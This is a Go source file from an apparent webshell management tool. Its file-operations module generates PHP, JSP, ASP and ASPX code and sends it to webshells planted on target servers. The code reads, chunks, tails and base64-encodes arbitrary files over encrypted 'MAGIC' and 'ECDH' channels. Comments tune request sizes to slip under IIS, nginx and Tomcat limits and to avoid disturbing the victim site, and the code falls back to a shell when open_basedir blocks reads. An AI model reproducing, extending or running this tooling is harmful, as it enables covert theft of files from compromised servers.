package fileops

import (
	"context"
	"crypto/aes"
	"crypto/cipher"
	"crypto/hmac"
	"crypto/rand"
	"crypto/sha256"
	"encoding/base64"
	"encoding/binary"
	"encoding/hex"
	"errors"
	"fmt"
	"io"
	"log/slog"
	"os"
	"regexp"
	"strconv"
	"strings"
	"sync"
	"sync/atomic"
	"time"

	"aspartame/internal/engine/csgen"
	"aspartame/internal/engine/jpsexec"
	"aspartame/internal/engine/shell"
	"aspartame/internal/httpx"
	"aspartame/internal/model"
)

// 本文件对等 Java：
//   - FileManageService.readFileContent / saveFileContent
//   - DownloadService（getRemoteFileSize / readRemoteFileBytes / readFileHead / readFileChunk）
//   - UploadService（单块 base64；ASP 32KB 分块 + 回滚）
//
// 统一编码：上传/下载行列一律 base64（MimeDecoder 容忍换行），避免二进制损坏。
// 分块（Stage 4 细化计划 §4）：
//   - PHP/JSP：真分块（offset 读 / CREATE-TRUNCATE + APPEND 写）；
//   - ASP：64KB 分块（每块写 .partN 部件 → 末尾单次流式合并，O(n)）；
//   - CS：1MB 分块（CREATE-TRUNCATE + FileMode.Append，兼容 IIS maxRequestLength）。

const (
	// 所有语言默认走「涓流」：分块更小、单请求占用目标工作线程更短。
	// 目标站点通常与业务共用 PHP-FPM/IIS/Tomcat 线程池，MB 级请求遇到慢盘会
	// 长时间占住 worker，站点自己的请求只能排队。256KB 与已验证稳定的 ASPX U2
	// 涓流块一致；确需提速可用 ASPARTAME_UPLOAD_WORKERS/PACE_MS 调整。
	// PHP 直连（EVAL/None）单块上限 1MB：每块一次 file_put_contents，
	// 请求体约 1.4MB，仍低于 PHP 默认 post_max_size=8M；编码壳在
	// uploadChunkLimit 里按膨胀率单独压到 256/512KB。
	chunkPHP = 1 << 20
	// JSP 首块仍用 256KB 探路；编码/隧道模式允许自适应放大到 384KB
	//（base64 后约 514KB，低于 nginx 默认 1MB），只减少请求次数，不并发。
	chunkJSP = 256 << 10
	// ASP 分块默认 60KB：实测这台 2 核 IIS8 上 90KB 反而慢约 15%
	// （VBScript/findstr 处理大文本更慢），60KB 是最优。高延迟链路若
	// 想减少往返，可用环境变量 ASPARTAME_ASP_CHUNK（字节）调大，
	// 并同步调大 IIS AspMaxRequestEntityAllowed；运行期遇到 400/413 会自动降块重试。
	chunkASPDefault = 60_000
	// ASCII 壳：base64(块) 再 ASCII 三倍展开，60KB 会产出 ~243KB 请求体，
	// 超过 IIS 经典 ASP 默认的 200KB（AspMaxRequestEntityAllowed）→ ASP 0104。
	chunkASPASCII = 39_999 // 3 的倍数：~160KB 请求体，留足余量
	minASPChunk   = 12_000

	chunkASPX  = 256 << 10 // 直连 256KB（IIS maxRequestLength 默认 4MB）；隧道/编码器再降到 384KB 以下
	chunkDL    = 256 << 10 // 下载探路块：单次请求占用更短，避免拖慢站点
	chunkDLMax = 512 << 10 // 下载自适应上限：单块 <1s 才升到 512KB，慢目标停在探路块
	// 整读上限：语言不支持真分块时，超过它直接报错（40MB）。
	maxWholeRead = 40 << 20
)

// chunkASP 是 ASP 上传分块的实际上限（可被环境变量覆盖）。
var chunkASP = resolveASPChunk()

func resolveASPChunk() int {
	n := chunkASPDefault
	if v := strings.TrimSpace(os.Getenv("ASPARTAME_ASP_CHUNK")); v != "" {
		if parsed, err := strconv.Atoi(v); err == nil && parsed >= minASPChunk {
			n = parsed
		}
	}
	if n < minASPChunk {
		n = minASPChunk
	}
	return alignChunk3(n)
}

func isMagicCard(card *model.Card) bool {
	if card == nil {
		return false
	}
	enc := strings.TrimSpace(card.Encryptor)
	return strings.EqualFold(enc, "MAGIC") || strings.EqualFold(enc, "MAGIC_XOR")
}

// isEncodedCard 判断卡片是否走编码/隧道协议（EVAL/Base58/ASCII/MAGIC/ECDH...）。
// 这类协议的单块请求体比原文大约 1.33~2.38 倍，JSP 的 384KB 上限就是按
// nginx 默认 1MB 留的余量。
func isEncodedCard(card *model.Card) bool {
	if card == nil {
		return false
	}
	enc := strings.ToLower(strings.TrimSpace(card.Encryptor))
	return enc != "" && enc != "none"
}

// uploadChunkLimit 按语言/协议返回最大安全上传分块。
//
// 计算口径（按常见默认限制）：
//   - nginx client_max_body_size 1MB；IIS 经典 ASP 请求体约 200KB；
//     IIS ASP.NET maxRequestLength 4MB；Tomcat maxPostSize 2MB。
//   - JSP MAGIC/ECDH：Java 源码内嵌 base64 → 编译成类 → base64 → 加密帧 → base64，
//     HTTP body 约为原文的 2.38 倍；384KB 约 920KB，低于 nginx 默认 1MB。
//   - PHP MAGIC/ECDH：PHP 源码内嵌 base64 → 加密帧 → base64，约 1.79 倍；
//     256KB 时 HTTP body 远低于 nginx 默认 1MB。
//   - ASPX/ASHX/ASMX 隧道/编码器：约 2.38 倍，256KB 约 610KB；直连同样按 256KB。
//   - ASP：60KB 原文 base64+脚本约 140KB，低于 IIS 200KB，所有协议保持 60KB。
func uploadChunkLimit(card *model.Card, chunk int) int {
	lang := langOf(card)
	enc := ""
	if card != nil {
		enc = strings.ToLower(strings.TrimSpace(card.Encryptor))
	}
	tunnel := enc == "magic" || enc == "magicxor" || enc == "ecdh" || enc == "ecdh_xor"
	encoded := enc != "" && enc != "none"
	switch lang {
	case "PHP":
		if tunnel {
			return 512 << 10
		}
		// EVAL/INPUT_EVAL/None 是原始 PHP 代码，请求体只膨胀 base64 的 1.33 倍；
		// ASCII 壳是 3 位十进制，再 base64 一次约 4 倍，必须保持小块；
		// Base58/Base64/XOR 约 1.33~1.78 倍，压到 512KB。
		switch enc {
		case "ascii":
			return 256 << 10
		case "eval", "input_eval", "none", "":
			return 1 << 20
		default:
			return 512 << 10
		}
	case "JSP":
		if tunnel || encoded {
			return 384 << 10
		}
		return chunk
	case "ASP":
		return chunk
	case "ASPX", "ASHX", "ASMX":
		if tunnel || encoded {
			return 384 << 10
		}
		return chunk
	}
	return chunk
}

func tunnelChunk(card *model.Card, chunk int) int {
	if limit := uploadChunkLimit(card, chunk); limit > 0 && chunk > limit {
		return limit
	}
	return chunk
}

// jspUploadMaxChunk 返回 JSP 分块上传的单块上限。
//
// 首块仍由 initialUploadChunk 从 256KB 探路；只有编码/隧道模式才允许
// 自适应放大到 384KB。这样：
//   - 单请求仍然只占一个目标 worker，不并发；
//   - 块间让路（paceTuner）不变，请求频率反而略降；
//   - 请求体约 514KB，低于 nginx 默认 1MB；若目标限制更小，现有
//     isPayloadTooLarge 分支会自动降块重试。
func jspUploadMaxChunk(card *model.Card) int {
	maxChunk := tunnelChunk(card, chunkJSP)
	if isEncodedCard(card) {
		if lim := uploadChunkLimit(card, chunkJSP*3/2); lim > maxChunk {
			maxChunk = lim
		}
	}
	return maxChunk
}

// 自适应上传分块的参数：
//   - 首块 256KB 先探路，慢目标也能在几秒内看到第一次进度；
//   - 单块超过 5s 就减半（不低于 256KB），1s 内完成则加倍（不超过配置上限）；
//   - ASP 的 64KB 配置不受影响（initial=min(max,256KB)）。
const (
	uploadProbeChunk = 256 << 10
	uploadSlowChunk  = 5 * time.Second
	uploadFastChunk  = time.Second
	// ASP 的块更大（60-90KB+），一次往返本来就要几百毫秒到几秒；
	// 用同一组阈值会永远停在 60KB，因此单独放宽。
	aspUploadSlowChunk = 10 * time.Second
	aspUploadFastChunk = 4 * time.Second
)

func initialUploadChunk(max int) int {
	if max <= 0 {
		return uploadProbeChunk
	}
	if max > uploadProbeChunk {
		return uploadProbeChunk
	}
	return max
}

func adaptUploadChunk(current, max int, elapsed time.Duration) int {
	return adaptUploadChunkWith(current, max, elapsed, uploadFastChunk, uploadSlowChunk, uploadProbeChunk)
}

func adaptUploadChunkWith(current, max int, elapsed, fast, slow time.Duration, floor int) int {
	if current <= 0 || max <= 0 {
		return current
	}
	if floor <= 0 {
		floor = 1
	}
	if elapsed > slow && current > floor {
		next := current / 2
		if next < floor {
			next = floor
		}
		return next
	}
	if elapsed < fast && current < max {
		next := current * 2
		if next > max {
			next = max
		}
		return next
	}
	return current
}

func adaptUploadChunkFor(lang string, current, max int, elapsed time.Duration) int {
	if lang == "ASP" {
		return adaptUploadChunkWith(current, max, elapsed, aspUploadFastChunk, aspUploadSlowChunk, minASPChunk)
	}
	return adaptUploadChunk(current, max, elapsed)
}

// alignChunk3 把分块大小对齐到 3 的倍数（base64 无填充，ASP 多块 .b64 可直接拼接）。
func alignChunk3(n int) int {
	if n < 3 {
		return 3
	}
	return n - n%3
}

// alignChunk3Up 向上对齐到 3 的倍数（用于并行区间边界，避免区间数超过 worker 数）。
func alignChunk3Up(n int) int {
	if n < 3 {
		return 3
	}
	if n%3 == 0 {
		return n
	}
	return n + (3 - n%3)
}

// magicFrameChunkFor 返回 MAGIC 协议下文件读写分块上限（下载/分块读取用）。
func magicFrameChunkFor(card *model.Card) int {
	switch langOf(card) {
	case "PHP":
		return 512 << 10
	case "JSP":
		return 384 << 10
	case "ASP":
		return 64 << 10
	default: // ASPX / ASHX / ASMX
		return 384 << 10
	}
}

// ---- 基准测量 ----

// ChunkTiming 是分块上传中单次请求的计时（speed 子命令用于探测通道吞吐上限）。
// Index<0 表示 ASP 的"部件合并"请求（Bytes=文件大小）。
type ChunkTiming struct {
	Index   int           `json:"index"`
	Bytes   int           `json:"bytes"`
	Elapsed time.Duration `json:"elapsedMs"`
	Err     string        `json:"err,omitempty"`
}

// BenchUpload 按指定块大小把 data 上传到 path，并记录每块耗时。
// 与 Upload 同一代码路径（含 ASP 部件+合并），只是多带统计；用于测量
// 不同载荷大小下的真实吞吐与 IIS/容器请求体上限。
func (s *Service) BenchUpload(ctx context.Context, card *model.Card, path string, data []byte, chunk int) ([]ChunkTiming, OpResult) {
	chunk = tunnelChunk(card, chunk)
	stats := make([]ChunkTiming, 0, len(data)/chunk+2)
	res := s.uploadChunkedStat(ctx, card, path, data, true, chunk, nil, &stats)
	return stats, res
}

// ---- 读 ----

// ReadHead 读文件前 n 字节（HEX 预览 / 编辑器预读）。
func (s *Service) ReadHead(ctx context.Context, card *model.Card, path string, n int) ([]byte, error) {
	lang := langOf(card)
	p := sanitizePath(normPath(path), lang)
	if n <= 0 {
		n = 1 << 20
	}
	// MAGIC 单帧装不下 6MB 预览（尤其 2 字节 LEN 的旧壳）；PHP 支持 offset，
	// 按 magicFrameChunkFor 分块读，避免前端一直等一个巨大响应。
	if isMagicCard(card) && lang == "PHP" && n > magicFrameChunkFor(card) {
		return s.readChunkedBytes(ctx, card, path, n, false)
	}
	if lang == "PHP" && s.preferShell(card, p) {
		if buf, serr := s.phpShellReadChunk(ctx, card, p, 0, int64(n)); serr == nil {
			return buf, nil
		}
	}

	var cmd string
	switch lang {
	case "PHP":
		cmd = "$f = fopen('" + p + "', 'rb');" +
			"$data = fread($f, " + strconv.Itoa(n) + ");" +
			"fclose($f);" +
			"echo base64_encode($data);"
	case "JSP":
		if jpsexec.IsMode(card.Encryptor) {
			cmd = jpsexec.Call(jpsexec.OpRead, p, "0", strconv.Itoa(n))
			break
		}
		cmd = "try {" +
			"byte[] all = java.nio.file.Files.readAllBytes(java.nio.file.Paths.get(\"" + p + "\"));" +
			"int headLen = Math.min(" + strconv.Itoa(n) + ", all.length);" +
			"byte[] head = java.util.Arrays.copyOf(all, headLen);" +
			"out.print(java.util.Base64.getEncoder().encodeToString(head));" +
			"} catch (Throwable t) { out.print(\"ERR:READ:\" + t); }"
	case "ASP":
		cmd = aspReadHeadBase64Expr(vbsString(p), n)
	case "ASPX", "ASHX", "ASMX":
		if jpsexec.IsDotNetMode(card.Encryptor) {
			cmd = jpsexec.CallDotNet(jpsexec.OpRead, p, "0", strconv.Itoa(n))
			break
		}
		cmd = csgen.ReadBase64Partial(csDialectOf(card), normPath(path), n)
	default:
		return nil, methodNotSupported(lang)
	}
	data, err := s.decodeBase64Response(ctx, card, cmd, TimeoutTransfer)
	if lang == "PHP" && s.shellReady(card) && err == nil && len(data) == 0 && n > 0 {
		if size, serr := s.phpShellFileSize(ctx, card, p); serr == nil && size > 0 {
			if buf, serr := s.phpShellReadChunk(ctx, card, p, 0, int64(n)); serr == nil {
				s.markShell(card, p)
				return buf, nil
			}
		}
	}
	if err != nil && lang == "PHP" && s.shellReady(card) {
		if buf, serr := s.phpShellReadChunk(ctx, card, p, 0, int64(n)); serr == nil {
			s.markShell(card, p)
			return buf, nil
		}
	}
	return data, err
}

// errHeadSizeMissing 表示目标未按约定回传大小行（文件不存在/旧格式），调用方回退旧路径。
var errHeadSizeMissing = errors.New("目标未返回文件大小行")

// decodeSizedBase64Response 执行「首行=文件大小、其余=base64 数据」的读取脚本并拆包。
// 与 decodeBase64Response 同口径的错误处理，额外要求首行是十进制大小（-1 视为无大小）。
func (s *Service) decodeSizedBase64Response(ctx context.Context, card *model.Card, cmd string, timeout time.Duration) ([]byte, int64, error) {
	resp := s.exec(ctx, card, cmd, timeout)
	if resp.Err != nil && resp.Status != 404 {
		return nil, -1, resp.Err
	}
	if resp.Status != 0 && !resp.OK && resp.Status != 404 {
		return nil, -1, fmt.Errorf("HTTP请求失败: %d", resp.Status)
	}
	body := strings.TrimSpace(shell.StripBanner(resp.RawBody))
	if isReadErrorBody(body) {
		return nil, -1, fmt.Errorf("读取失败: %s", clip(body, 300))
	}
	// 空文件：脚本只回一行大小，没有数据行。
	if !strings.Contains(body, "\n") {
		if size, err := strconv.ParseInt(body, 10, 64); err == nil && size >= 0 {
			return []byte{}, size, nil
		}
		return nil, -1, errHeadSizeMissing
	}
	idx := strings.IndexByte(body, '\n')
	sizeStr := strings.TrimSpace(body[:idx])
	b64body := strings.TrimSpace(body[idx+1:])
	if up := strings.ToUpper(sizeStr); strings.HasPrefix(up, "ERR") || strings.HasPrefix(up, "ERROR") {
		return nil, -1, fmt.Errorf("读取失败: %s", clip(body, 300))
	}
	size, err := strconv.ParseInt(sizeStr, 10, 64)
	if err != nil || size < 0 {
		return nil, -1, errHeadSizeMissing
	}
	if isReadErrorBody(b64body) {
		return nil, -1, fmt.Errorf("读取失败: %s", clip(b64body, 300))
	}
	if b64body == "" {
		return []byte{}, size, nil
	}
	decoded, err := shell.Decode(&shell.Response{Status: resp.Status, OK: resp.OK, Body: b64body, RawBody: b64body}, shell.Base64, card)
	if err != nil {
		return nil, -1, fmt.Errorf("Base64 解码失败: %w", err)
	}
	return decoded.Bytes, size, nil
}

// ReadHeadWithSize 读文件前 n 字节并尽量同包回传文件总大小（size<0 表示该协议无大小通道，
// 调用方再补一次 FileSize，与旧的 FileSize+ReadHead 两包行为一致）。
// 支持同包回传：PHP、JSP 源码、ASPX/ASHX/ASMX 源码路径；预编译 op 类、ASP、
// PHP shell 降级、MAGIC PHP 超单帧预览走旧 ReadHead 并返回 size=-1。
func (s *Service) ReadHeadWithSize(ctx context.Context, card *model.Card, path string, n int) ([]byte, int64, error) {
	lang := langOf(card)
	p := sanitizePath(normPath(path), lang)
	if n <= 0 {
		n = 1 << 20
	}
	fallback := func() ([]byte, int64, error) {
		data, err := s.ReadHead(ctx, card, path, n)
		return data, -1, err
	}

	var cmd string
	switch lang {
	case "PHP":
		if s.preferShell(card, p) {
			return fallback()
		}
		if isMagicCard(card) && n > magicFrameChunkFor(card) {
			return fallback()
		}
		cmd = "$f=@fopen('" + p + "','rb');if(!$f){echo '-1'.chr(10);}else{$sz=@filesize('" + p + "');" +
			"if($sz===false)$sz=0;$d=@fread($f," + strconv.Itoa(n) + ");fclose($f);" +
			"echo $sz.chr(10).base64_encode($d===false?'':$d);}"
	case "JSP":
		if jpsexec.IsMode(card.Encryptor) {
			return fallback()
		}
		cmd = "try {" +
			"java.io.RandomAccessFile raf = new java.io.RandomAccessFile(\"" + p + "\", \"r\");" +
			"long len = raf.length();" +
			"int n = (int)Math.min((long)" + strconv.Itoa(n) + ", len); if (n < 0) n = 0;" +
			"byte[] buf = new byte[n];" +
			"int read = 0; while (read < n) { int r = raf.read(buf, read, n - read); if (r < 0) break; read += r; }" +
			"raf.close();" +
			"out.print(len + \"\\n\" + java.util.Base64.getEncoder().encodeToString(read == n ? buf : java.util.Arrays.copyOf(buf, read)));" +
			"} catch (Throwable t) { out.print(\"ERR:READ:\" + t); }"
	case "ASPX", "ASHX", "ASMX":
		if jpsexec.IsDotNetMode(card.Encryptor) {
			return fallback()
		}
		cmd = csgen.ReadBase64PartialWithSize(csDialectOf(card), normPath(path), n)
	default:
		return fallback()
	}

	data, size, err := s.decodeSizedBase64Response(ctx, card, cmd, TimeoutTransfer)
	if err != nil {
		// 同包路径失败回退旧 ReadHead（含其 open_basedir/shell 降级逻辑），只多花一次失败尝试。
		return fallback()
	}
	return data, size, nil
}

// ReadAll 读整个文件（不超过 maxWholeRead 保护）。
func (s *Service) ReadAll(ctx context.Context, card *model.Card, path string) ([]byte, error) {
	lang := langOf(card)
	p := sanitizePath(normPath(path), lang)
	if s.preferShell(card, p) {
		if size, err := s.FileSize(ctx, card, path); err == nil {
			if size > int64(maxWholeRead) {
				return nil, fmt.Errorf("文件超过 %d MB 保护上限，请使用下载或 HEX 分段查看", maxWholeRead>>20)
			}
			if buf, err := s.phpShellReadChunk(ctx, card, p, 0, size); err == nil {
				return buf, nil
			}
		}
	}
	// MAGIC PHP 的整文件读取同样要分块：单帧/单响应过大时前端会长时间等待。
	if isMagicCard(card) && lang == "PHP" {
		return s.readChunkedBytes(ctx, card, path, maxWholeRead, true)
	}
	// PHP/JSP 支持按 offset 读取：大文件分段读，避免一次响应几十 MB，
	// 把目标 PHP-FPM/Tomcat 的工作线程长时间占住、拖慢站点。
	if lang == "PHP" || lang == "JSP" {
		if size, err := s.FileSize(ctx, card, path); err == nil && size > int64(chunkDL) {
			if size > maxWholeRead {
				return nil, fmt.Errorf("文件超过 %d MB 保护上限，请使用下载或 HEX 分段查看", maxWholeRead>>20)
			}
			// 大小已确切知道：读满 size 即结束，不再探 EOF。
			return s.readChunkedBytesSized(ctx, card, path, int(size), true, size)
		}
	}

	var cmd string
	switch lang {
	case "PHP":
		cmd = "echo base64_encode(file_get_contents('" + p + "'));"
	case "JSP":
		if jpsexec.IsMode(card.Encryptor) {
			cmd = jpsexec.Call(jpsexec.OpRead, p, "0", "0")
			break
		}
		cmd = "try { out.print(java.util.Base64.getEncoder().encodeToString(java.nio.file.Files.readAllBytes(java.nio.file.Paths.get(\"" + p + "\")))); } " +
			"catch (Throwable t) { out.print(\"ERR:READ:\" + t); }"
	case "ASP":
		cmd = aspReadBase64Expr(vbsString(p))
	case "ASPX", "ASHX", "ASMX":
		if jpsexec.IsDotNetMode(card.Encryptor) {
			cmd = jpsexec.CallDotNet(jpsexec.OpRead, p, "0", "0")
			break
		}
		cmd = csgen.ReadBase64(csDialectOf(card), normPath(path))
	default:
		return nil, methodNotSupported(lang)
	}
	data, err := s.decodeBase64Response(ctx, card, cmd, TimeoutTransfer)
	if lang == "PHP" && s.shellReady(card) && err == nil && len(data) == 0 {
		// open_basedir + display_errors=Off 时 PHP 可能静默返回空串；
		// 用 shell 确认真实大小，避免把有内容的文件显示成空文件。
		if size, serr := s.phpShellFileSize(ctx, card, p); serr == nil && size > 0 {
			if size > int64(maxWholeRead) {
				return nil, fmt.Errorf("文件超过 %d MB 保护上限，请使用下载或 HEX 分段查看", maxWholeRead>>20)
			}
			if buf, serr := s.phpShellReadChunk(ctx, card, p, 0, size); serr == nil {
				s.markShell(card, p)
				return buf, nil
			}
		}
	}
	if err != nil && lang == "PHP" {
		// 先确认文件存在且拿到真实大小，避免把“文件不存在”误判成空文件。
		if size, serr := s.FileSize(ctx, card, path); serr == nil {
			if size > int64(maxWholeRead) {
				return nil, fmt.Errorf("文件超过 %d MB 保护上限，请使用下载或 HEX 分段查看", maxWholeRead>>20)
			}
			if buf, serr := s.phpShellReadChunk(ctx, card, p, 0, size); serr == nil {
				s.markShell(card, p)
				return buf, nil
			}
		}
	}
	return data, err
}

// readChunkedBytes 用 ReadChunk 按 MAGIC 安全块大小读取最多 limit 字节。
// whole=true 时超过 limit 视为错误；false 时只读前 limit 字节（HEX/预览）。
// knownSize>=0 表示调用方已拿到精确文件大小（limit 应等于该值）：
// 读满 limit 即 EOF，不再多发一个探 1 字节的 EOF 包（并发变大按快照语义截断）。
func (s *Service) readChunkedBytes(ctx context.Context, card *model.Card, path string, limit int, whole bool) ([]byte, error) {
	return s.readChunkedBytesSized(ctx, card, path, limit, whole, -1)
}

// readChunkedBytesSized 是 readChunkedBytes 的已知大小变体（见上）。
func (s *Service) readChunkedBytesSized(ctx context.Context, card *model.Card, path string, limit int, whole bool, knownSize int64) ([]byte, error) {
	chunk := magicFrameChunkFor(card)
	if chunk <= 0 {
		chunk = 1 << 20
	}
	out := make([]byte, 0, min(limit, chunk*2))
	tuner, paced := newPaceTuner()
	for off := 0; off < limit; off += chunk {
		want := min(chunk, limit-off)
		t0 := time.Now()
		b, err := s.ReadChunk(ctx, card, path, int64(off), int64(want))
		if err != nil {
			return nil, err
		}
		out = append(out, b...)
		if len(b) < want {
			return out, nil
		}
		if paced && off+chunk < limit {
			if !sleepCtx(ctx, tuner.next(time.Since(t0))) {
				return nil, ctx.Err()
			}
		}
	}
	if whole && knownSize < 0 {
		// limit 可能正好等于文件大小（ReadAll 会按 FileSize 传 limit）：读完 limit
		// 不代表超限，必须再探一字节确认 EOF，否则 >256KB 的 JSP/ECDH 文件会被误报。
		// knownSize>=0 时大小已确切知道（limit==该大小），跳过这个探测包。
		extra, err := s.ReadChunk(ctx, card, path, int64(limit), 1)
		if err != nil {
			return nil, err
		}
		if len(extra) > 0 {
			return nil, fmt.Errorf("文件超过 %s 保护上限，请使用下载或 HEX 分段查看", humanSize(int64(limit)))
		}
	}
	return out, nil
}

// ReadChunk 真分块读（仅 PHP/JSP 支持 offset；其余返回 ErrNoOffset）。
func (s *Service) ReadChunk(ctx context.Context, card *model.Card, path string, offset, length int64) ([]byte, error) {
	if cap := magicFrameChunkFor(card); isMagicCard(card) && length > int64(cap) {
		length = int64(cap)
	}
	lang := langOf(card)
	p := sanitizePath(normPath(path), lang)
	if s.preferShell(card, p) {
		if buf, err := s.phpShellReadChunk(ctx, card, p, offset, length); err == nil {
			return buf, nil
		}
	}

	var cmd string
	switch lang {
	case "PHP":
		cmd = "$f = fopen('" + p + "', 'rb');" +
			"fseek($f, " + strconv.FormatInt(offset, 10) + ");" +
			"$data = fread($f, " + strconv.FormatInt(length, 10) + ");" +
			"fclose($f);" +
			"echo base64_encode($data);"
	case "JSP":
		if jpsexec.IsMode(card.Encryptor) {
			cmd = jpsexec.Call(jpsexec.OpRead, p, strconv.FormatInt(offset, 10), strconv.FormatInt(length, 10))
			break
		}
		cmd = "try {" +
			"java.io.RandomAccessFile raf = new java.io.RandomAccessFile(\"" + p + "\", \"r\");" +
			"long len = raf.length();" +
			"long off = " + strconv.FormatInt(offset, 10) + "L; if (off > len) off = len;" +
			"int n = (int)Math.min((long)" + strconv.FormatInt(length, 10) + ", len - off); if (n < 0) n = 0;" +
			"byte[] buf = new byte[n];" +
			"raf.seek(off);" +
			"int read = 0; while (read < n) { int r = raf.read(buf, read, n - read); if (r < 0) break; read += r; }" +
			"raf.close();" +
			"out.print(java.util.Base64.getEncoder().encodeToString(read == n ? buf : java.util.Arrays.copyOf(buf, read)));" +
			"} catch (Throwable t) { out.print(\"ERR:READ:\" + t); }"
	default:
		return nil, ErrNoOffset
	}
	data, err := s.decodeBase64Response(ctx, card, cmd, TimeoutTransfer)
	if lang == "PHP" && s.shellReady(card) && err == nil && len(data) == 0 && length > 0 {
		// open_basedir 下 fopen 返回 false，部分环境 display_errors=Off 时
		// 会得到“空内容”而不是报错；用 shell 复核一次真实大小再补读。
		if size, serr := s.phpShellFileSize(ctx, card, p); serr == nil && size > offset {
			if buf, serr := s.phpShellReadChunk(ctx, card, p, offset, length); serr == nil {
				s.markShell(card, p)
				return buf, nil
			}
		}
	}
	if err != nil && lang == "PHP" {
		if buf, serr := s.phpShellReadChunk(ctx, card, p, offset, length); serr == nil {
			s.markShell(card, p)
			return buf, nil
		}
	}
	return data, err
}

// ErrNoOffset 表示目标语言不支持按 offset 分块。
var ErrNoOffset = fmt.Errorf("目标语言不支持分块读取")

// ReadTail 读取文件末尾最多 maxBytes 字节并解码为文本（Windows 实时输出用）。
// 每个语言在目标机内部计算文件大小并 seek，只回传尾部，避免整文件反复传输。
func (s *Service) ReadTail(ctx context.Context, card *model.Card, path string, maxBytes int) (string, error) {
	if maxBytes <= 0 {
		maxBytes = 256 << 10
	}
	lang := langOf(card)
	p := sanitizePath(normPath(path), lang)
	n := strconv.Itoa(maxBytes)
	if lang == "PHP" && s.preferShell(card, p) {
		if buf, serr := s.phpShellTail(ctx, card, p, int64(maxBytes)); serr == nil {
			return decodeTailText(buf, maxBytes), nil
		}
	}

	var cmd string
	switch lang {
	case "PHP":
		cmd = "$f = @fopen('" + p + "', 'rb');" +
			"if (!$f) { echo 'ERR:READ_OPEN'; } else {" +
			"$st = fstat($f); $size = $st['size'];" +
			"$start = $size > " + n + " ? $size - " + n + " : 0;" +
			"fseek($f, $start);" +
			"$data = fread($f, " + n + ");" +
			"fclose($f);" +
			"echo base64_encode($data);" +
			"}"
	case "JSP":
		if jpsexec.IsMode(card.Encryptor) {
			cmd = jpsexec.Call(jpsexec.OpTail, p, n)
			break
		}
		cmd = "try {" +
			"java.io.RandomAccessFile raf = new java.io.RandomAccessFile(\"" + p + "\", \"r\");" +
			"long len = raf.length();" +
			"long start = len > (long)" + n + " ? len - (long)" + n + " : 0L;" +
			"int n = (int)(len - start);" +
			"byte[] buf = new byte[n];" +
			"raf.seek(start);" +
			"int read = raf.read(buf, 0, n);" +
			"raf.close();" +
			"if (read < 0) read = 0;" +
			"out.print(java.util.Base64.getEncoder().encodeToString(read == n ? buf : java.util.Arrays.copyOf(buf, read)));" +
			"} catch (Throwable t) { out.print(\"ERR:READ:\" + t); }"
	case "ASP":
		cmd = aspReadTailBase64Expr(vbsString(p), maxBytes)
	case "ASPX", "ASHX", "ASMX":
		if jpsexec.IsDotNetMode(card.Encryptor) {
			cmd = jpsexec.CallDotNet(jpsexec.OpTail, p, n)
			break
		}
		cmd = csgen.ReadBase64Tail(csDialectOf(card), normPath(path), maxBytes)
	default:
		return "", methodNotSupported(lang)
	}

	data, err := s.decodeBase64Response(ctx, card, cmd, TimeoutDefault)
	if lang == "PHP" && s.shellReady(card) && err == nil && len(data) == 0 {
		if buf, serr := s.phpShellTail(ctx, card, p, int64(maxBytes)); serr == nil && len(buf) > 0 {
			s.markShell(card, p)
			return decodeTailText(buf, maxBytes), nil
		}
	}
	if err != nil && lang == "PHP" && s.shellReady(card) {
		if buf, serr := s.phpShellTail(ctx, card, p, int64(maxBytes)); serr == nil {
			s.markShell(card, p)
			return decodeTailText(buf, maxBytes), nil
		}
	}
	if err != nil {
		return "", err
	}
	return decodeTailText(data, maxBytes), nil
}

// decodeTailText 探测编码并解码尾部字节；从文件中间截断时丢掉首行残片。
func decodeTailText(data []byte, maxBytes int) string {
	enc := shell.DetectEncoding(data)
	// 无 BOM 的 UTF-16LE 尾部按 ASCII 探不出来，用零字节分布兜底。
	if enc == "ASCII" && len(data) >= 8 && data[1] == 0 && data[3] == 0 {
		enc = "UTF-16LE"
	}
	text := httpx.DecodeBytes(data, enc, "")
	// 读到 maxBytes 说明是从文件中间截断的，首行可能只有半行/半个字符，丢掉。
	if len(data) >= maxBytes {
		if i := strings.IndexByte(text, '\n'); i >= 0 {
			text = text[i+1:]
		} else {
			text = ""
		}
	}
	return text
}

// isReadErrorBody 判断响应是否是目标端返回的明文错误（而非 base64 内容）。
// 宽松 base64 解码会静默丢弃 "ERR:READ_FAIL" 里的 ':'、'_'，解出几字节垃圾并
// 误报成功（ASP 上传文件对 IUSR 不可读时实测），因此必须先按前缀拦下。
func isReadErrorBody(body string) bool {
	upper := strings.ToUpper(strings.TrimSpace(body))
	for _, p := range []string{"ERR:", "ERR_", "ERROR:"} {
		if strings.HasPrefix(upper, p) {
			return true
		}
	}
	return false
}

// decodeBase64Response 执行并 base64 解码（MimeDecoder 容忍换行）。
func (s *Service) decodeBase64Response(ctx context.Context, card *model.Card, cmd string, timeout time.Duration) ([]byte, error) {
	resp := s.exec(ctx, card, cmd, timeout)
	if resp.Err != nil && resp.Status != 404 {
		slog.Warn("fileops: 读取文件请求失败", "card", card.Name, "type", card.Type, "os", card.OS,
			"status", resp.Status, "err", resp.Err, "body", clip(strings.TrimSpace(resp.RawBody), 500))
		return nil, resp.Err
	}
	if resp.Status != 0 && !resp.OK && resp.Status != 404 {
		slog.Warn("fileops: 读取文件 HTTP 失败", "card", card.Name, "type", card.Type, "os", card.OS,
			"status", resp.Status, "body", clip(strings.TrimSpace(resp.RawBody), 500))
		return nil, fmt.Errorf("HTTP请求失败: %d", resp.Status)
	}
	if eb := strings.TrimSpace(shell.StripBanner(resp.RawBody)); isReadErrorBody(eb) {
		slog.Warn("fileops: 读取文件返回错误", "card", card.Name, "type", card.Type, "os", card.OS,
			"body", clip(eb, 500))
		return nil, fmt.Errorf("读取失败: %s", clip(eb, 300))
	}
	decoded, err := shell.Decode(resp, shell.Base64, card)
	if err != nil {
		body := strings.TrimSpace(resp.RawBody)
		// 关键调试信息：把目标端原始响应（JSP 编译器异常 / PHP Fatal error / 权限错误）
		// 原样写进服务端日志，用户直接复制 time=... 这几行即可定位。
		slog.Warn("fileops: 读取文件响应解码失败", "card", card.Name, "type", card.Type, "os", card.OS,
			"status", resp.Status, "decodeErr", err, "body", clip(body, 1200))
		if strings.HasPrefix(body, "ERR") || strings.HasPrefix(body, "Parse error") || strings.Contains(body, "Fatal error") {
			return nil, fmt.Errorf("读取失败: %s", clip(body, 300))
		}
		return nil, fmt.Errorf("Base64 解码失败: %w", err)
	}
	return decoded.Bytes, nil
}

// ReadText 读文本文件（自动探测编码），返回内容/大小/编码。
